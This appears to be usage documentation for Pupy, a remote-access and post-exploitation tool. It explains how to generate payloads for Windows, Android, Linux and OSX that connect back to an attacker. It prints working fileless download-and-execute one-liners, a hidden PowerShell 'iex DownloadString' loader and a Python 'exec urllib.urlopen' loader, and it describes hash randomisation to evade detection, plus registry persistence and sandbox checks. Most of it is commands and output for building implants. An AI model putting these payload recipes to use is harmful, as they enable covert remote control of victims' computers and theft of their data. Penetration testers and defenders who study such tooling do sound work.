The "client" here refers to pupy's payload running on the victim, and the "server" here refers to the pupy's payload running on the attacker, independently of who initiate the connection (bind or reverse shell).

All available launchers, transports and scriptlets can be seen using the command : 
```bash
$ python pupygen.py -l
```

## Launchers
Pupy launchers is an abstraction layer to change the behavior of pupy clients before the connection starts.
You can list available launchers with the command :
```bash
$ python pupygen.py -h
```
The `connect` launcher doesn't do anything special before "client" connecting to the "server" using the configured transport. The `bind` launcher works like the connect launcher but the "server" needs to connect on the "client".
The `auto_proxy` launcher will try to connect directly to the server, but if it fails, it will try to find the proxy configuration by various methods depending on the OS and attempt to connect using each potential proxy found. 

## Transport Types
The transport define what protocol pupy will use to exfiltrate. Transports are usually customizable through the launcher options. The default transport used is ssl if none is supplied. Note that Pupy is compatible with obfsproxy's awesome transports like [obfs3](https://gitweb.torproject.org/pluggable-transports/obfsproxy.git/tree/doc/obfs3/obfs3-protocol-spec.txt) or [scramblesuit](http://www.cs.kau.se/philwint/scramblesuit/).

## Generate Binaries
payload.py (generated with ./pupygen.py -f py) can be run on windows, linux and osx directly. All dependencies and chosen scriptlets are embedded. However some functionalities won't work on windows like the process migration which needs the compiled binaries.
### On Windows
To generate binaries on windows you can use the precompiled binaries templates :
```bash
$ usage: pupygen.py [-h]
                  [-f {client,py,pyinst,py_oneliner,ps1,ps1_oneliner,rubber_ducky}]
                  [-O {android,windows,linux}] [-A {x86,x64}] [-S] [-o OUTPUT]
                  [-D OUTPUT_DIR] [-s SCRIPTLET] [-l] [-E] [--no-use-proxy]
                  [--randomize-hash]
                  [--oneliner-listen-port ONELINER_LISTEN_PORT]
                  [--debug-scriptlets] [--debug] [--workdir WORKDIR]
                  [{bind,auto_proxy,dnscnc,connect}] ...

### Generate payloads for Windows, Linux, OSX and Android.

positional arguments:
  {bind,auto_proxy,dnscnc,connect}
                        Choose a launcher. Launchers make payloads behave
                        differently at startup.
  launcher_args         launcher options

optional arguments:
  -h, --help            show this help message and exit
  -f {client,py,pyinst,py_oneliner,ps1,ps1_oneliner,rubber_ducky}, --format {client,py,pyinst,py_oneliner,ps1,ps1_oneliner,rubber_ducky}
                        (default: client)
  -O {android,windows,linux}, --os {android,windows,linux}
                        Target OS (default: windows)
  -A {x86,x64}, --arch {x86,x64}
                        Target arch (default: x86)
  -S, --shared          Create shared object
  -o OUTPUT, --output OUTPUT
                        output path
  -D OUTPUT_DIR, --output-dir OUTPUT_DIR
                        output folder
  -s SCRIPTLET, --scriptlet SCRIPTLET
                        offline python scriptlets to execute before starting
                        the connection. Multiple scriptlets can be privided.
  -l, --list            list available formats, transports, scriptlets and
                        options
  -E, --prefer-external
                        In case of autodetection prefer external IP
  --no-use-proxy        Don't use the target's proxy configuration even if it
                        is used by target (for ps1_oneliner only for now)
  --randomize-hash      add a random string in the exe to make it's hash
                        unknown
  --oneliner-listen-port ONELINER_LISTEN_PORT
                        Port used by oneliner listeners ps1,py (default: 8080)
  --debug-scriptlets    don't catch scriptlets exceptions on the client for
                        debug purposes
  --debug               build with the debug template (the payload open a
                        console)
  --workdir WORKDIR     Set Workdir (Default = current workdir)


$ ./pupygen.py connect --host 192.168.2.131:443
binary generated with config :
OUTPUT_PATH = /opt/pupy/pupy/pupyx86.exe
LAUNCHER = 'connect'
LAUNCHER_ARGS = ['--host', '192.168.2.131:443']
SCRIPTLETS = []
```

Another option is to use the powershell oneliner format to deploy pupy from memory using powershell : 
```bash
$ ./pupygen.py -f ps1_oneliner connect --host 192.168.0.1:443 --transport http
[+] copy/paste this one-line loader to deploy pupy without writing on the disk :
 --- 
powershell.exe -w hidden -c "iex(New-Object System.Net.WebClient).DownloadString('http://192.168.0.1:8080/p')"
 --- 
[+] Started http server on 0.0.0.0:8080 
[+] waiting for a connection ...
```
pupygen.py can embed offline scriptlets with the exe/dll you generate. These scripts will be executed before connecting back and can be used to add some offline capabilities like adding persistence through registry, checking for sandboxed environment, ... etc

### On Android
```bash
$ ./pupygen.py -O android connect --host 192.168.2.131:443
[+] packaging the apk ... (can take a 10-20 seconds)
...
jar signed.

binary generated with config :
OUTPUT_PATH = /opt/pupy/pupy.apk
LAUNCHER = 'connect'
LAUNCHER_ARGS = ['--host', '192.168.2.131:443']
SCRIPTLETS = []
```

### On Linux & OSX
There is multiple options.
The first one is generate a pure python payload and the victim needs to have installed python:
```
$ ./pupygen.py -f py connect --transport ssl --host 192.168.1.1
[+] generating payload ...
embedding /usr/local/lib/python2.7/dist-packages/rpyc ...
embedding /opt/pupy/pupy/network ...
[+] payload successfully generated with config :
OUTPUT_PATH = /opt/pupy/pupy/pupy_packed.py
LAUNCHER = 'connect'
LAUNCHER_ARGS = ['--transport', 'ssl', '--host', '192.168.1.1']
SCRIPTLETS = []
```
Once the script executed on the linux/OSX host, you should have a pupy session. All non-standard dependencies are packaged inside the payload and loaded from memory.  
The same thing can be loaded remotely from a single line by using the py_oneliner format. This method has the advantage of not leaving any trace on the disk and can be deployed easily from a ssh shell using ssh tunnels
```
$ ./pupygen.py -f py_oneliner connect --transport ssl --host 192.168.1.1
```
then execute follow the instructions. Your python one-liner should looks like : 
```
python -c 'import urllib;exec urllib.urlopen("http://X.X.X.X:8080/index").read()'
```
For linux another option is to generate an ELF with
```
./pupygen.py -f client -O linux -A x64 -o linux (or ./pupygen.py -f client -O linux -A x64 -o linux connect --host 192.168.xxx.xxx:443 -t ssl)
```
but now it's failed, it will warning "[-] payload generation failed: Template not found (...\pupyx64.lin)"

The third option is use pyinstaller to package a linux/OSX payload to create a standalone binary. This method has the advantage to work even if there is no recent/compatible python version installed on the host. You may need the following hidden imports in your .spec file :
- rpyc
- pycrypto
- rsa
- pyasn1
- uuid
- pty
- tty
